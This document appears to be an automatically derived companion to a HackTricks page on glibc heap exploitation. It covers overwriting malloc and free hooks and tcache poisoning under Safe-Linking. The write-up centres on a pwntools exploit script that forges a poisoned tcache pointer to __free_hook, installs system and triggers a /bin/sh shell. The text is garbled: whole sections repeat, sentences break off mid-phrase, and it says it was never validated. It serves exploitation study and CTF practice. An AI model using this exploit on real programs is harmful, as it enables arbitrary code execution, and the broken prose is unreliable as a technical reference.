# WWW2Exec - malloc hook & free hook

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DDA5FA2225BC704A`
> Repository: HackTricks-wiki/hacktricks
> Original path: src/binary-exploitation/arbitrary-write-2-exec/aw2exec-__malloc_hook.md
> Source: https://github.com/HackTricks-wiki/hacktricks/blob/fa80fac5c88b43a9f461fcf47f4fe5962178e48e/src/binary-exploitation/arbitrary-write-2-exec/aw2exec-__malloc_hook.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Unknown
**Difficulty:** 

## Description

As you can Official GNU site, the variable malloc_hook is a pointer pointing to the address of a function that will be called whenever malloc() is called stored in the data section of the libc library. Therefore, if this address is overwritten with a One Gadget for example and malloc is called, the One Gadget will be called.[[1]](#references) To call malloc it's possible to wait for the program to call it or by calling printf("%10000$c") which allocates too bytes many making libc calling malloc to allocate them in the heap.[[2]](#references) More info about One Gadget in: {{#ref}} ../rop-return-oriented-programing/ret2lib/one-gadget.md {{#endref}} [!WARNING] Note that hooks are disabled for

## Concept

As you can Official GNU site, the variable malloc_hook is a pointer pointing to the address of a function that will be called whenever malloc() is called stored in the data section of the libc library. Therefore, if this address is overwritten with a One Gadget for example and malloc is called, the One Gadget will be called.[[1]](#references) To call malloc it's possible to wait for the program to call it or by calling printf("%10000$c") which allocates too bytes many making libc calling malloc to allocate them in the heap.[[2]](#references) More info about One Gadget in: {{#ref}} ../rop-return-oriented-programing/ret2lib/one-gadget.md {{#endref}} [!WARNING] Note that hooks are disabled for

## Objective

Reproduce the documented solution for WWW2Exec - malloc hook & free hook and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Free Hook
- Tcache poisoning & Safe-Linking (glibc 2.32 – 2.33)
- Tcache poisoning & Safe-Linking (glibc 2.32 – 2.33) (command 2)

## Tools

pwntools, gdb, file

## Phases

### analysis: Free Hook

This was abused in one of the example from the page abusing a fast bin attack after having abused an unsorted bin attack: {{#ref}} ../libc-heap/unsorted-bin-attack.md {{#endref}} It's posisble to find the address of free_hook if the binary has symbols with the following command: In the post you can find a step by step guide on how to locate the address of the free hook without symbols.[[4]](#references) As summary, in the free function: gef➤ x/20i free 0xf75dedc0 : push ebx 0xf75dedc1 : call 0xf

```bash
gef➤  p &__free_hook
```

### analysis: Tcache poisoning & Safe-Linking (glibc 2.32 – 2.33)

glibc 2.32 introduced Safe-Linking – an integrity-check that protects the *single*-linked lists used by tcache and fast-bins. Instead of storing a raw forward pointer (fd), ptmalloc now stores it *obfuscated* with the following macro:[[5]](#references) Consequences for exploitation: 1. A heap leak is mandatory – the attacker must know the runtime value of chunk_addr >> 12 to craft a valid obfuscated pointer. 2. Only the *full* 8-byte pointer can be forged; single-byte partial overwrites will not

```c
#define PROTECT_PTR(pos, ptr) (((size_t)(pos) >> 12) ^ (size_t)(ptr))
#define REVEAL_PTR(ptr)       PROTECT_PTR(&ptr, ptr)
```

### analysis: Tcache poisoning & Safe-Linking (glibc 2.32 – 2.33) (command 2)

glibc 2.32 introduced Safe-Linking – an integrity-check that protects the *single*-linked lists used by tcache and fast-bins. Instead of storing a raw forward pointer (fd), ptmalloc now stores it *obfuscated* with the following macro:[[5]](#references) Consequences for exploitation: 1. A heap leak is mandatory – the attacker must know the runtime value of chunk_addr >> 12 to craft a valid obfuscated pointer. 2. Only the *full* 8-byte pointer can be forged; single-byte partial overwrites will not

```py
from pwn import *

libc = ELF("/lib/x86_64-linux-gnu/libc.so.6")
p    = process("./vuln")

# 1. Leak a heap pointer (e.g. via UAF or show-after-free)
heap_leak   = u64(p.recvuntil(b"\n")[:6].ljust(8, b"\x00"))
heap_base   = heap_leak & ~0xfff
fd_key      = heap_base >> 12  # value used by PROTECT_PTR
log.success(f"heap @ {hex(heap_base)}")

# 2. Prepare two same-size chunks and double-free one of them
a = malloc(0x48)
b = malloc(0x48)
free(a)
free(b)
free(a)           # tcache double-free ⇒ poisoning primitive

# 3. Forge obfuscated fd that points to __free_hook
free_hook = libc.sym['__free_hook']
poison    = free_hook ^ fd_key
edit(a, p64(poison))  # overwrite fd of tcache entry

# 4. Two mallocs: the second one returns a pointer to __free_hook
malloc(0x48)           # returns chunk a
c = malloc(0x48)       # returns chunk @ __free_hook
edit(c, p64(libc.sym['system']))

# 5. Trigger
bin_sh = malloc(0x48)
edit(bin_sh, b"/bin/sh\x00")
free(bin_sh)
```

## Source

- Repository: `HackTricks-wiki/hacktricks`
- Path: `src/binary-exploitation/arbitrary-write-2-exec/aw2exec-__malloc_hook.md`
- Commit: `fa80fac5c88b43a9f461fcf47f4fe5962178e48e`
- URL: https://github.com/HackTricks-wiki/hacktricks/blob/fa80fac5c88b43a9f461fcf47f4fe5962178e48e/src/binary-exploitation/arbitrary-write-2-exec/aw2exec-__malloc_hook.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
